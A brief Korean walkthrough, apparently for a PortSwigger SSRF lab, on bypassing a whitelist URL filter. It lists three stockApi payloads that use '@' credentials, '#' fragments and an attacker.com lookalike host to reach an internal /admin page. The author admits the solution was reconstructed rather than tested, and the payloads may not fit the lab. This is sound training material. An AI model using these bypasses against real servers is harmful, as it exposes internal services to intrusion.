# 화이트리스트 기반 입력 필터가 있는 SSRF

- 원문: [Lab](https://portswigger.net/web-security/ssrf/lab-ssrf-with-whitelist-filter)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

화이트리스트 필터(호스트가 반드시 localhost 포함 등)를 우회.

## 풀이

URL 파싱 차이를 이용한다.

```
stockApi=http://localhost:80@192.168.0.1/admin   (@ 뒤가 실제 호스트)
stockApi=http://localhost#@192.168.0.1/admin
stockApi=http://localhost.attacker.com/
```

## 포인트

- 인증정보(@)·프래그먼트(#)로 파서를 속여 실제 목적지를 바꾼다.
